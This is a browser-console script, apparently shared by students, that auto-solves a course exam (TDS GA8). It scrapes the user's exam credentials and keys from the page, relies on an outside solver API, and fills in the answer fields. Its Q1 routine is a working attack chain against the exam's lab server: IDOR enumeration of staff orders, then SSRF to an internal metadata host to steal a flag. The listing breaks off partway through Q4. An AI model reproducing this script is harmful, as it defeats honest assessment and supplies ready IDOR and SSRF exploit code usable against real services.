// GA8 Console Solver v2 — paste into browser console on the exam page
// https://exam.sanand.workers.dev/tds-2026-09-ga8
// Auto-extracts everything: email, quizSign, attest_key, question data
// Uses the live API at HF Space for hosted services (Q6/Q7/Q8/Q9)

(async () => {
  "use strict";

  const API_BASE = "https://23f1000805-tds-roe-solver-api-t12026.hf.space/t3ga8";
  const VERSION = "4.5.0";

  // ─── Helpers ───
  const $ = (sel) => document.querySelector(sel);
  const $$ = (sel) => [...document.querySelectorAll(sel)];
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  function log(msg, type = "info") {
    const colors = { info: "#6cf", warn: "#fc6", error: "#f66", success: "#6f6" };
    console.log(`%c[GA8] ${msg}`, `color:${colors[type] || "#fff"};font-weight:bold`);
  }

  // ─── Auto-extract user credentials from the exam page ───
  function getUser() {
    if (window._ga8User) return window._ga8User;

    let email, quizSign;

    // 1. URL params
    const params = new URLSearchParams(location.search);
    email = params.get("email");
    quizSign = params.get("quizSign");

    // 2. Page links containing quizSign (exam renders "Begin engagement" etc.)
    if (!email || !quizSign) {
      for (const a of document.querySelectorAll('a[href*="quizSign"]')) {
        try {
          const u = new URL(a.href, location.origin);
          email = email || u.searchParams.get("email");
          quizSign = quizSign || u.searchParams.get("quizSign");
          if (email && quizSign) break;
        } catch {}
      }
    }

    // 3. Pre/code elements (curl commands, etc.)
    if (!email || !quizSign) {
      for (const el of document.querySelectorAll("pre, code")) {
        const m = (el.textContent || "").match(/email=([^\s&"']+).*?quizSign=([^\s&"']+)/);
        if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2]); break; }
      }
    }

    // 4. Anywhere in page HTML
    if (!email || !quizSign) {
      const m = document.body.innerHTML.match(/email=([^&\s"'<>]+)(?:&amp;|&)quizSign=([^&\s"'<>]+)/);
      if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2].replace(/&amp;/g, "&")); }
    }

    // 5. Fallback: prompt
    if (!email || !quizSign) {
      log("Could not auto-detect credentials from page. Manual entry needed.", "warn");
      email = email || prompt("Enter your exam email:");
      quizSign = quizSign || prompt("Paste your quizSign (from exam page URL or question links):");
    }

    if (!email || !quizSign) throw new Error("Need email & quizSign. Open this from the exam page.");

    window._ga8User = { email, quizSign };
    log(`User: ${email}`, "success");
    return { email, quizSign };
  }

  // ─── Robust fetch with retry ───
  async function fetchJSON(url, opts = {}, retries = 2) {
    for (let attempt = 0; attempt <= retries; attempt++) {
      try {
        const r = await fetch(url, opts);
        const ct = r.headers.get("content-type") || "";
        if (!ct.includes("json")) {
          const txt = await r.text();
          if (attempt < retries) { await sleep(1000); continue; }
          throw new Error(`Expected JSON, got ${ct.split(";")[0]}: ${txt.substring(0, 150)}`);
        }
        const j = await r.json();
        if (!r.ok) {
          const msg = j.error || j.message || j.detail || `HTTP ${r.status}`;
          if (r.status >= 500 && attempt < retries) { await sleep(1000 * (attempt + 1)); continue; }
          throw new Error(msg);
        }
        return j;
      } catch (e) {
        if (e.message.includes("Expected JSON") || e.message.includes("HTTP")) throw e;
        if (attempt >= retries) throw e;
        await sleep(1000 * (attempt + 1));
      }
    }
  }

  function setAnswer(questionId, value) {
    const el = document.getElementById(questionId);
    if (!el) { log(`Field ${questionId} not found on page`, "warn"); return false; }
    const val = typeof value === "string" ? value : JSON.stringify(value);
    el.value = val;
    el.dispatchEvent(new Event("input", { bubbles: true }));
    el.dispatchEvent(new Event("change", { bubbles: true }));
    log(`Set ${questionId} = ${val.substring(0, 100)}${val.length > 100 ? "..." : ""}`, "success");
    return true;
  }

  // ─── Startup: pre-fetch all important data ───
  const _cache = {};
  async function prefetch(user) {
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    log("Pre-fetching exam data...");

    const fetches = [
      // Per-service attest keys (each Q6/Q7/Q8 has its OWN key!)
      fetchJSON(`/questionData?${qs}&questionId=q-durable-resume-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q6 = d.attest_key;
      }).catch(() => {}),
      fetchJSON(`/questionData?${qs}&questionId=q-merkle-vault-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q7 = d.attest_key;
      }).catch(() => {}),
      fetchJSON(`/questionData?${qs}&questionId=q-codebreaker-server`).then(d => {
        if (d.attest_key) _cache.attest_key_q8 = d.attest_key;
      }).catch(() => {}),
      // Q10 characters
      fetchJSON(`/questionData?${qs}&questionId=q-tiniest-brain-server`).then(d => {
        _cache.q10 = d;
      }).catch(() => {}),
      // Q4 formal brief
      fetchJSON(`/formal/?${qs}`).then(d => {
        _cache.q4 = d;
      }).catch(() => {}),
      // Q5 spec brief
      fetchJSON(`/spec/?${qs}`).then(d => {
        _cache.q5 = d;
      }).catch(() => {}),
    ];

    await Promise.allSettled(fetches);

    // Try to pick up AI Pipe token if the exam page already cached it
    if (globalThis.aiPipeToken) _cache.aiPipeToken = globalThis.aiPipeToken;

    const found = [];
    const keyCount = [_cache.attest_key_q6, _cache.attest_key_q7, _cache.attest_key_q8].filter(Boolean).length;
    if (keyCount) found.push(`${keyCount} attest keys`);
    if (_cache.q10?.characters) found.push(`Q10 chars=${_cache.q10.characters}`);
    if (_cache.q4?.data) found.push("Q4 brief");
    if (_cache.q5?.settings) found.push(`Q5 settings(${_cache.q5.settings.length})`);
    if (_cache.aiPipeToken) found.push("AI Pipe token");
    log(`Pre-fetched: ${found.length ? found.join(", ") : "none (try opening questions first)"}`, found.length ? "success" : "warn");
  }

  // ─── Deep object search helper ───
  function deepFind(obj, key) {
    if (!obj || typeof obj !== "object") return undefined;
    if (key in obj) return obj[key];
    for (const v of Object.values(obj)) {
      const found = deepFind(v, key);
      if (found !== undefined) return found;
    }
    return undefined;
  }

  // ─── Find an array of account-like objects anywhere in a response ───
  function findStaffArray(obj) {
    if (!obj || typeof obj !== "object") return null;
    for (const v of Object.values(obj)) {
      if (Array.isArray(v) && v.length && typeof v[0] === "object" &&
          v.some(e => e && (e.vendor_ref || e.vendorRef || e.ref || e.kid || e.key_id))) {
        return v;
      }
    }
    for (const v of Object.values(obj)) {
      if (v && typeof v === "object") {
        const found = findStaffArray(v);
        if (found) return found;
      }
    }
    return null;
  }

  // ─── Q1: Burn Notice — IDOR → access control → SSRF chain ───
  async function solveQ1(user) {
    log("Q1: Starting burn engagement...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;

    // Step 1: Start engagement — the brief itself carries the staff_block
    let data = await fetchJSON(`/burn/?${qs}`);
    log(`Q1: Brief keys: ${Object.keys(data).join(", ")}`);
    let session = deepFind(data, "session") || deepFind(data, "session_token") || deepFind(data, "token");
    const briefRef = deepFind(data, "authorized_vendor_ref") || deepFind(data, "vendor_ref");
    if (!briefRef) {
      log(`Q1: Brief: ${JSON.stringify(data).substring(0, 800)}`, "warn");
      throw new Error("Q1: No authorized_vendor_ref in brief — see logged structure");
    }
    log(`Q1: authorized_vendor_ref=${briefRef}`);

    // staff_block is a DESCRIPTOR: staff orders are scattered across a per-learner
    // id range [starts_at, starts_at + spans]. Enumerate that range via IDOR.
    const sb = data.staff_block || data.staffBlock || {};
    const startAt = Number(sb.starts_at ?? sb.startsAt ?? sb.start ?? 0);
    const spans = Number(sb.spans ?? sb.span ?? sb.count ?? 400);
    if (!startAt) {
      log(`Q1: No staff_block.starts_at — brief: ${JSON.stringify(data).substring(0, 800)}`, "warn");
      throw new Error("Q1: Missing staff_block range in brief");
    }
    log(`Q1: scanning staff orders ${startAt}..${startAt + spans} (IDOR)`);

    let adminOrderId = null, serviceKid = null;
    const matchAcct = (acct) =>
      acct && (acct.vendor_ref || acct.vendorRef || acct.ref) === briefRef;
    const kidOf = (acct) =>
      acct.kid || acct.key_id || acct.keyId || acct.service_kid || acct.svc_kid;

    // Scan the range in parallel batches. Reading orders is safe reconnaissance;
    // we only verify vendor_ref before USING a key, so scanning cannot taint.
    const ids = [];
    for (let k = startAt; k <= startAt + spans; k++) ids.push(k);
    const BATCH = 15;
    let loggedRaw = false;
    for (let b = 0; b < ids.length && !serviceKid; b += BATCH) {
      const slice = ids.slice(b, b + BATCH);
      const orders = await Promise.all(slice.map((id) =>
        fetchJSON(`/burn/orders?id=${id}&session=${encodeURIComponent(session || "")}&${qs}`, {}, 0)
          .then((o) => ({ id, o })).catch(() => null)
      ));
      for (const res of orders) {
        if (!res || !res.o) continue;
        const order = res.o;
        if (!loggedRaw) {
          log(`Q1: sample staff order ${res.id}: ${JSON.stringify(order).substring(0, 300)}`);
          loggedRaw = true;
        }
        // The staff order may hold one account or a small array of them.
        let accts = findStaffArray(order);
        if (!accts) {
          const direct = deepFind(order, "staff") || deepFind(order, "service_account") ||
                         deepFind(order, "account");
          accts = Array.isArray(direct) ? direct : (direct ? [direct] : [order]);
        }
        for (const acct of accts) {
          if (matchAcct(acct)) {
            adminOrderId = res.id;
            serviceKid = kidOf(acct);
            log(`Q1: MATCH order=${res.id}, kid=${serviceKid}`, "success");
            break;
          }
        }
        if (serviceKid) break;
      }
    }

    if (!serviceKid) throw new Error("Q1: No account matched the authorized vendor_ref in the staff range — see sample order log");

    // The session is STATEFUL: the server tracks which step you are on. The
    // parallel scan discarded the per-read sessions, so re-read the admin order
    // sequentially to obtain a session that encodes "service key found".
    const confirm = await fetchJSON(
      `/burn/orders?id=${adminOrderId}&session=${encodeURIComponent(session || "")}&${qs}`);
    session = deepFind(confirm, "session") || session;
    // Re-extract the kid from the confirmed order (authoritative).
    {
      let accts = findStaffArray(confirm);
      if (!accts) {
        const direct = deepFind(confirm, "staff") || deepFind(confirm, "service_account") || deepFind(confirm, "account");
        accts = Array.isArray(direct) ? direct : (direct ? [direct] : [confirm]);
      }
      const m = accts.find(matchAcct);
      if (m) serviceKid = kidOf(m) || serviceKid;
    }
    log(`Q1: confirmed order ${adminOrderId}, session refreshed`);

    // Step 3: Access internal service with kid (threaded session)
    const internal = await fetchJSON(
      `/burn/internal?kid=${encodeURIComponent(serviceKid)}&session=${encodeURIComponent(session || "")}&${qs}`);
    session = deepFind(internal, "session") || session;
    // The runbook leaks the metadata target. It may be a bare host or a full
    // URL (e.g. doc.internal_metadata = "http://metadata-xxxx.svc.internal/flag").
    let metaRaw = deepFind(internal, "internal_metadata") || deepFind(internal, "internal_metadata_url") ||
      deepFind(internal, "metadata_host") || deepFind(internal, "metadataHost") ||
      deepFind(internal, "metadata_url") || deepFind(internal, "host");
    if (!metaRaw) {
      // Last resort: scan the whole runbook text for a metadata-*.svc.internal host.
      const m = JSON.stringify(internal).match(/https?:\/\/[^"'\s]*metadata[^"'\s]*|metadata-[a-z0-9]+\.svc\.internal[^"'\s]*/i);
      if (m) metaRaw = m[0];
    }
    if (!metaRaw) {
      log(`Q1: internal: ${JSON.stringify(internal).substring(0, 500)}`, "warn");
      throw new Error("Q1: No metadata target in internal runbook");
    }
    // Normalise: build the fetch URL and derive the bare host for the answer.
    let metaUrl, metadataHost;
    if (/^https?:\/\//i.test(metaRaw)) {
      metaUrl = metaRaw;
      try { metadataHost = new URL(metaRaw).host; } catch (e) { metadataHost = metaRaw.replace(/^https?:\/\//, "").split("/")[0]; }
      if (!/\/flag\b/.test(metaUrl)) metaUrl = metaUrl.replace(/\/+$/, "") + "/flag";
    } else {
      metadataHost = metaRaw.replace(/^https?:\/\//, "").split("/")[0];
      metaUrl = `http://${metadataHost}/flag`;
    }
    log(`Q1: metadata_host=${metadataHost} (fetch ${metaUrl})`);

    // Step 4: SSRF — fetch flag from the internal metadata host
    const ssrf = await fetchJSON(
      `/burn/fetch?url=${encodeURIComponent(metaUrl)}&session=${encodeURIComponent(session || "")}&${qs}`);
    const flag = deepFind(ssrf, "flag") || deepFind(ssrf, "FLAG");
    if (!flag) {
      log(`Q1: SSRF response: ${JSON.stringify(ssrf).substring(0, 400)}`, "warn");
      throw new Error("Q1: No flag from SSRF — see logged response");
    }
    log(`Q1: flag=${flag}`, "success");

    return { admin_order_id: adminOrderId, service_kid: serviceKid, metadata_host: metadataHost, flag };
  }

  // ─── Q2: Phish Desk — pixel-font link OCR + header classification ───
  // The lookalike-link cases are rendered as pixel-font PNGs. A deterministic
  // 5x7 glyph decoder reads the link domain exactly (no flaky tesseract.js),
  // then a mismatch vs the email's own claimed_brand_domain = lookalike_link.
  // (Decoder + classifier adapted from the open 24f3002017/ga8-solver helper.)
  const PIXEL_FONT = {
    A: [".###.", "#...#", "#...#", "#####", "#...#", "#...#", "#...#"],
    B: ["####.", "#...#", "#...#", "####.", "#...#", "#...#", "####."],
    C: [".###.", "#...#", "#....", "#....", "#....", "#...#", ".###."],
    D: ["####.", "#...#", "#...#", "#...#", "#...#", "#...#", "####."],
    E: ["#####", "#....", "#....", "####.", "#....", "#....", "#####"],
    F: ["#####", "#....", "#....", "####.", "#....", "#....", "#...."],
    G: [".###.", "#...#", "#....", "#.###", "#...#", "#...#", ".###."],
    H: ["#...#", "#...#", "#...#", "#####", "#...#", "#...#", "#...#"],
    I: [".###.", "..#..", "..#..", "..#..", "..#..", "..#..", ".###."],
    J: ["..###", "...#.", "...#.", "...#.", "...#.", "#..#.", ".##.."],
    K: ["#...#", "#..#.", "#.#..", "##...", "#.#..", "#..#.", "#...#"],
    L: ["#....", "#....", "#....", "#....", "#....", "#....", "#####"],
    M: ["#...#", "##.##", "#.#.#", "#...#", "#...#", "#...#", "#...#"],
    N: ["#...#", "##..#", "#.#.#", "#..##", "#...#", "#...#", "#...#"],
    O: [".###.", "#...#", "#...#", "#...#", "#...#", "#...#", ".###."],
    P: ["####.", "#...#", "#...#", "####.", "#....", "#....", "#...."],
    Q: [".###.", "#...#", "#...#", "#...#", "#.#.#", "#..#.", ".##.#"],
    R: ["####.", "#...#", "#...#", "####.", "#.#..", "#..#.", "#...#"],
    S: [".###.", "#...#", "#....", ".###.", "....#", "#...#", ".###."],
    T: ["#####", "..#..", "..#..", "..#..", "..#..", "..#..", "..#.."],
    U: ["#...#", "#...#", "#...#", "#...#", "#...#", "#...#", ".###."],
    V: ["#...#", "#...#", "#...#", "#...#", "#...#", ".#.#.", "..#.."],
    W: ["#...#", "#...#", "#...#", "#.#.#", "#.#.#", "##.##", "#...#"],
    X: ["#...#", "#...#", ".#.#.", "..#..", ".#.#.", "#...#", "#...#"],
    Y: ["#...#", "#...#", ".#.#.", "..#..", "..#..", "..#..", "..#.."],
    Z: ["#####", "....#", "...#.", "..#..", ".#...", "#....", "#####"],
    0: [".###.", "#...#", "#..##", "#.#.#", "##..#", "#...#", ".###."],
    1: ["..#..", ".##..", "..#..", "..#..", "..#..", "..#..", ".###."],
    2: [".###.", "#...#", "....#", "...#.", "..#..", ".#...", "#####"],
    3: ["#####", "...#.", "..#..", "...#.", "....#", "#...#", ".###."],
    4: ["...#.", "..##.", ".#.#.", "#..#.", "#####", "...#.", "...#."],
    5: ["#####", "#....", "####.", "....#", "....#", "#...#", ".###."],
    6: ["..##.", ".#...", "#....", "####.", "#...#", "#...#", ".###."],
    7: ["#####", "....#", "...#.", "..#..", ".#...", ".#...", ".#..."],
    8: [".###.", "#...#", "#...#", ".###.", "#...#", "#...#", ".###."],
    9: [".###.", "#...#", "#...#", ".####", "....#", "...#.", ".##.."],
    ".": [".....", ".....", ".....", ".....", ".....", ".##..", ".##.."],
    "-": [".....", ".....", ".....", "#####", ".....", ".....", "....."],
    _: [".....", ".....", ".....", ".....", ".....", ".....", "#####"],
  };
  const PIXEL_FONT_LOOKUP = (() => {
    const lookup = {};
    for (const [ch, rows] of Object.entries(PIXEL_FONT)) {
      const cols = [];
      for (let c = 0; c < 5; c++) if (rows.some((r) => r[c] === "#")) cols.push(c);
      if (!cols.length) continue;
      const a = Math.min(...cols), b = Math.max(...cols);
      lookup[rows.map((r) => r.slice(a, b + 1)).join("/")] = ch;
    }
    return lookup;
  })();
  async function decodePixelText(blob) {
    let bitmap;
    if (typeof createImageBitmap === "function") bitmap = await createImageBitmap(blob);
    else bitmap = await new Promise((res, rej) => {
      const img = new Image(); const url = URL.createObjectURL(blob);
      img.onload = () => { URL.revokeObjectURL(url); res(img); };
      img.onerror = (e) => { URL.revokeObjectURL(url); rej(e); };
      img.src = url;
    });
    const width = bitmap.width || bitmap.naturalWidth, height = bitmap.height || bitmap.naturalHeight;
    const canvas = document.createElement("canvas");
    canvas.width = width; canvas.height = height;
    const c2d = canvas.getContext("2d", { willReadFrequently: true });
    if (!c2d) throw new Error("Q2 OCR: canvas 2D unavailable");
    c2d.drawImage(bitmap, 0, 0);
    const { data } = c2d.getImageData(0, 0, width, height);
    const dark = new Uint8Array(width * height);
    let minX = width, maxX = -1, minY = height, maxY = -1;
    for (let y = 0; y < height; y++) for (let x = 0; x < width; x++) {
      const idx = (y * width + x) * 4, alpha = data[idx + 3];
      const lum = 0.299 * data[idx] + 0.587 * data[idx + 1] + 0.114 * data[idx + 2];
      if (alpha > 0 && lum < 128) {
        dark[y * width + x] = 1;
        if (x < minX) minX = x; if (x > maxX) maxX = x;
        if (y < minY) minY = y; if (y > maxY) maxY = y;
      }
    }
    if (maxX < 0) return "";
    const scale = Math.max(1, Math.round((maxY - minY + 1) / 7));
    const logicalH = 7, logicalW = Math.floor((maxX - minX + 1) / scale);
    const grid = Array.from({ length: logicalH }, () => new Uint8Array(logicalW));
    for (let r = 0; r < logicalH; r++) for (let c = 0; c < logicalW; c++) {
      let on = 0;
      for (let dy = 0; dy < scale && !on; dy++) for (let dx = 0; dx < scale; dx++) {
        const px = minX + c * scale + dx, py = minY + r * scale + dy;
        if (px < width && py < height && dark[py * width + px]) { on = 1; break; }
      }
      grid[r][c] = on;
    }
    const colHas = new Uint8Array(logicalW);
    for (let c = 0; c < logicalW; c++) for (let r = 0; r < logicalH; r++) if (grid[r][c]) { colHas[c] = 1; break; }
    const groups = []; let start = -1;
    for (let c = 0; c <= logicalW; c++) {
      const has = c < logicalW && colHas[c];
      if (has && start < 0) start = c;
      if (!has && start >= 0) { groups.push([start, c - 1]); start = -1; }
    }
    let text = "";
    for (const [a, b] of groups) {
      const rows = [];
      for (let r = 0; r < logicalH; r++) { let s = ""; for (let c = a; c <= b; c++) s += grid[r][c] ? "#" : "."; rows.push(s); }
      let ch = PIXEL_FONT_LOOKUP[rows.join("/")];
      if (!ch) {
        let best = null, bestDist = Infinity;
        for (const [tkey, tch] of Object.entries(PIXEL_FONT_LOOKUP)) {
          const trows = tkey.split("/");
          if (trows[0].length !== rows[0].length) continue;
          let dist = 0;
          for (let r = 0; r < logicalH; r++) for (let c = 0; c < rows[r].length; c++) if (rows[r][c] !== trows[r][c]) dist++;
          if (dist < bestDist) { bestDist = dist; best = tch; }
        }
        ch = bestDist <= 3 ? best : "?";
      }
      text += ch;
    }
    return text;
  }
  function normalizeLinkDomain(text) {
    let d = String(text || "").toUpperCase().replace(/[ \n]/g, "").replace(/^[.,;:-]+|[.,;:-]+$/g, "");
    d = d.replace(/HOFCBANK/g, "HDFCBANK"); // common D/O pixel confusion
    return d.toLowerCase();
  }
  function parseMailbox(value) {
    const s = String(value || "").trim();
    const m = s.match(/^(.*?)\s*<([^<>]+)>\s*$/);
    if (m) return { display: m[1].trim().replace(/^"(.*)"$/, "$1").replace(/^'(.*)'$/, "$1"), address: m[2].trim() };
    return { display: "", address: s };
  }
  function mailboxDomain(address) {
    const at = String(address || "").lastIndexOf("@");
    return at >= 0 ? String(address).slice(at + 1).toLowerCase() : "";
  }
  // Registrable domain ("mail.amazon.in" -> "amazon.in") so a legit same-brand
  // subdomain on From / Reply-To is not mistaken for a mismatch.
  function regDomainOf(d) {
    const p = String(d || "").toLowerCase().split(".");
    return p.length >= 2 ? p.slice(-2).join(".") : (p[0] || "");
  }
  // Header-only classification (proven logic, registrable-domain compares). The
  // lookalike-link signal is layered on separately in solveQ2 using the decoded
  // link-image domain vs the email's own claimed_brand_domain.
  function classifyPhishHeaders(email) {
    const auth = email.authentication_results || email.auth || email.authentication || {};
    const from = parseMailbox(email.from || email.sender || email.from_addr);
    const fromDomain = mailboxDomain(from.address);
    const replyDomain = mailboxDomain(parseMailbox(email.reply_to || email.replyTo).address);
    const claimedDomain = String(email.claimed_brand_domain || email.claimedBrandDomain || "").toLowerCase();
    const dmarc = String(auth.dmarc ?? email.dmarc ?? "").toLowerCase();
    const spf = String(auth.spf ?? email.spf ?? "").toLowerCase();
    const dkim = String(auth.dkim ?? email.dkim ?? "").toLowerCase();
    if (/fail/.test(dmarc)) return { verdict: "phish", indicator: "dmarc_fail" };
    if (/softfail|soft/.test(spf) || /\bfail\b/.test(spf) || /\bfail\b/.test(dkim))
      return { verdict: "phish", indicator: "spf_softfail" };
    if (claimedDomain && fromDomain && regDomainOf(claimedDomain) !== regDomainOf(fromDomain))
      return { verdict: "phish", indicator: "display_name_spoof" };
    if (replyDomain && fromDomain && regDomainOf(replyDomain) !== regDomainOf(fromDomain))
      return { verdict: "phish", indicator: "reply_to_mismatch" };
    return { verdict: "legit", indicator: "legitimate" };
  }

  async function solveQ2(user) {
    log("Q2: Fetching desk info...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const info = await fetchJSON(`/phish/?${qs}`);
    log(`Q2: Keys: ${Object.keys(info).join(", ")}`);

    // Discover the inbox endpoint from the `endpoints` field (dynamic)
    const endpoints = info.endpoints || {};
    log(`Q2: endpoints = ${JSON.stringify(endpoints)}`);
    let inboxUrl = endpoints.inbox || endpoints.messages || endpoints.list ||
      endpoints.fetch || endpoints.emails;
    // If endpoints holds URL-ish strings, pick the first that mentions inbox/message
    if (!inboxUrl) {
      for (const v of Object.values(endpoints)) {
        if (typeof v === "string" && /inbox|message|mail|fetch|list/i.test(v)) { inboxUrl = v; break; }
      }
    }
    if (!inboxUrl) inboxUrl = "/phish/inbox";
    // Normalise to same-origin path and attach auth
    if (!/^https?:/i.test(inboxUrl)) inboxUrl = inboxUrl.startsWith("/") ? inboxUrl : "/" + inboxUrl;
    const inboxFull = inboxUrl + (inboxUrl.includes("?") ? "&" : "?") + qs;
    log(`Q2: Fetching inbox: ${inboxUrl}`);

    const inbox = await fetchJSON(inboxFull);
    const messages = inbox.messages || inbox.emails || inbox.inbox || inbox.items ||
      (Array.isArray(inbox) ? inbox : []);
    if (!messages.length) {
      log(`Q2: Inbox response: ${JSON.stringify(inbox).substring(0, 400)}`, "warn");
      throw new Error("Q2: No messages in inbox");
    }
    log(`Q2: ${messages.length} messages. First: ${JSON.stringify(messages[0]).substring(0, 400)}`);
    log(`Q2: indicators = ${JSON.stringify(info.indicators)}`);
    log(`Q2: answer_format = ${JSON.stringify(info.answer_format)}`);

    // Exact exam tokens (never emit clean/auth_fail etc.) resolved from
    // info.indicators, with the documented GA8 set as a fallback.
    const fmt = JSON.stringify(info.answer_format || "") + JSON.stringify(info.rules || "") +
                JSON.stringify(info.indicators || "");
    const PHISH = /"?phish"?/i.test(fmt) ? "phish" : "phishing";
    const LEGIT = /"?legit"?/i.test(fmt) ? "legit" : /"?safe"?/i.test(fmt) ? "safe" : "legitimate";
    const IND = Array.isArray(info.indicators) && info.indicators.length ? info.indicators :
      ["legitimate", "dmarc_fail", "spf_softfail", "reply_to_mismatch", "display_name_spoof", "lookalike_link"];
    const pick = (...cands) => {
      for (const c of cands) { const h = IND.find((x) => String(x).toLowerCase() === c.toLowerCase()); if (h) return h; }
      for (const c of cands) { const h = IND.find((x) => String(x).toLowerCase().includes(c.toLowerCase())); if (h) return h; }
      return cands[cands.length - 1];
    };
    const TOK = {
      legitimate: pick("legitimate", "legit", "clean", "none", "ok"),
      dmarc_fail: pick("dmarc_fail", "dmarc"),
      spf_softfail: pick("spf_softfail", "spf_fail", "spf"),
      reply_to_mismatch: pick("reply_to_mismatch", "reply_to_spoof", "reply_to"),
      display_name_spoof: pick("display_name_spoof", "display_name", "lookalike_name"),
      lookalike_link: pick("lookalike_link", "lookalike", "link_spoof"),
    };
    const VERD = { phish: PHISH, legit: LEGIT };

    // Decode every email's link image with the deterministic pixel-font OCR,
    // then a mismatch against the email's own claimed_brand_domain = lookalike.
    const linkTmpl = endpoints.link_image || endpoints.link || endpoints.linkImage || "";
    const buildLinkUrl = (i) => {
      let u;
      if (linkTmpl) {
        u = String(linkTmpl).replace(/%3C|<\s*/gi, "<").replace("%3E", "").replace("<index>", i).replace("<i>", i);
        if (!String(u).includes(String(i))) u = String(linkTmpl).replace(/<[^>]*>/, i);
      } else {
        u = `/phish/link.png?i=${encodeURIComponent(i)}`;
      }
      if (!/^https?:/i.test(u)) u = u.startsWith("/") ? u : "/" + u;
      return u + (u.includes("?") ? "&" : "?") + qs;
    };
    const idOf = (m, idx) => (m.i !== undefined ? m.i : (m.id !== undefined ? m.id : idx));

    const linkDomains = new Map();
    await Promise.all(messages.map(async (m, idx) => {
      const i = idOf(m, idx);
      try {
        const res = await fetch(buildLinkUrl(i), { headers: { Accept: "image/png,image/*,*/*" }, credentials: "include" });
        if (!res.ok) throw new Error(`HTTP ${res.status}`);
        const raw = await decodePixelText(await res.blob());
        // A '?' = an unreadable glyph; treat the read as unreliable so we never
        // force a false lookalike — fall back to the header signals instead.
        const dom = (!raw || raw.includes("?")) ? "" : normalizeLinkDomain(raw);
        linkDomains.set(i, dom);
        log(`Q2: i=${i} link OCR → "${raw}"${dom ? "" : " (ignored)"}`);
      } catch (e) {
        linkDomains.set(i, "");
        log(`Q2: i=${i} link image failed (${e.message}) — header-only`, "warn");
      }
    }));

    const out = messages.map((m, idx) => {
      const i = idOf(m, idx);
      let c = classifyPhishHeaders(m);
      // Layer the lookalike signal only on emails the headers call legit: a true
      // lookalike passes auth and matches From, but its link domain differs from
      // the claimed brand domain. Blank/garbled OCR (dom="") never forces a flip.
      if (c.verdict === "legit") {
        const dom = linkDomains.get(i) || "";
        const claimed = String(m.claimed_brand_domain || m.claimedBrandDomain || "").toLowerCase();
        if (dom && claimed && dom !== claimed) {
          c = { verdict: "phish", indicator: "lookalike_link" };
          log(`Q2: i=${i} lookalike link "${dom}" vs claimed "${claimed}" → phish`, "success");
        }
      }
      return { i, verdict: VERD[c.verdict] || c.verdict, indicator: TOK[c.indicator] || c.indicator };
    });
    const phishCount = out.filter((r) => r.verdict === PHISH).length;
    const laCount = out.filter((r) => r.indicator === TOK.lookalike_link).length;
    log(`Q2: ${out.length} classified (${phishCount} ${PHISH}, ${laCount} lookalike)`, "success");
    return out;
  }

  // ─── Q3: Deep Research — walk memo chain ───
  function extractHandle(val) {
    if (!val) return "";
    if (typeof val === "string") return val;
    return val.handle || val.h || val.id || val.memo_id || JSON.stringify(val);
  }

  async function solveQ3(user) {
    log("Q3: Starting research run...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const start = await fetchJSON(`/research/?${qs}`);
    log(`Q3: Keys: ${Object.keys(start).join(", ")}`);
    let cursor = deepFind(start, "cursor");
    const entryHandle = extractHandle(start.entry || start.entry_memo || start.entry_handle);
    const authRef = start.authorized_project_ref || deepFind(start, "authorized_project_ref");
    const budget = start.read_budget || deepFind(start, "read_budget") || 50;
    const chainLen = start.chain_length || start.hops || 6;
    log(`Q3: entry=${entryHandle?.substring(0, 16)}..., authRef=${authRef}, budget=${budget}, need=${chainLen}`);

    // Cache docs by handle so backtracking doesn't re-spend the read budget.
    const cache = {};
    let reads = 0;

    async function readDoc(handle) {
      if (cache[handle]) return cache[handle];
      if (reads >= budget) return null;
      try {
        const doc = await fetchJSON(
          `/research/doc?h=${encodeURIComponent(handle)}&cursor=${encodeURIComponent(cursor)}&${qs}`, {}, 0);
        cursor = doc.cursor || cursor;
        reads++;
        cache[handle] = doc;
        return doc;
      } catch (e) {
        return null;
      }
    }

    const memoId = (d, h) => d.memo_id || d.id || d.memo || h;
    const lineItem = (d) => d.line_item_approved || d.line_item || d.approved || 0;

    // DFS: return the full chain of docs ending at the memo with completion_token.
    async function dfs(handle, depth, visited) {
      const doc = await readDoc(handle);
      if (!doc) return null;

      // Final authorisation memo carries the completion token.
      const token = doc.completion_token || doc.completionToken;
      if (token) return [{ handle, doc }];
      if (depth >= chainLen) return null;

      // Gather matching-ref children (reading each costs a budget unit).
      const related = doc.related_memos || doc.related || doc.links || [];
      const matching = [];
      for (const rel of related) {
        if (reads >= budget) break;
        const h = extractHandle(rel);
        if (!h || visited.has(h)) continue;
        const child = await readDoc(h);
        if (!child) break;
        const ref = child.project_ref || child.projectRef || deepFind(child, "project_ref");
        if (ref === authRef) matching.push(h);
      }

      // Recurse; the brief warns multiple siblings may match but only one continues.
      for (const h of matching) {
        const sub = await dfs(h, depth + 1, new Set([...visited, handle]));
        if (sub) return [{ handle, doc }, ...sub];
      }
      return null;
    }

    const path = await dfs(entryHandle, 1, new Set());

    if (!path) {
      // Fallback: return the best partial (entry + any matching first hops) for partial credit
      log(`Q3: No complete chain within budget (reads=${reads}/${budget})`, "warn");
      const entry = cache[entryHandle];
      const partial = entry ? [entryHandle] : [];
      return {
        total: 0, decision_code: "", chain: partial.map(h => memoId(cache[h], h)),
        completion_token: "",
        _note: "Incomplete walk — ran out of matching path within budget. Retry (fresh run).",
      };
    }

    const chain = path.map(({ handle, doc }) => memoId(doc, handle));
    const total = path.reduce((s, { doc }) => s + lineItem(doc), 0);
    const final = path[path.length - 1].doc;
    const decisionCode = final.decision_code || final.decisionCode || "";
    const completionToken = final.completion_token || final.completionToken || "";

    log(`Q3: chain=${chain.length} memos, total=${total}, reads=${reads}/${budget}, token=${completionToken ? "YES" : "NO"}`, "success");
    return { total, decision_code: decisionCode, chain, completion_token: completionToken };
  }

  // ─── Q4: Formaliser's Gauntlet — constraint solver ───
  async function solveQ4(user) {
    log("Q4: Getting formal brief...");
    const data = _cache.q4 || await (async () => {
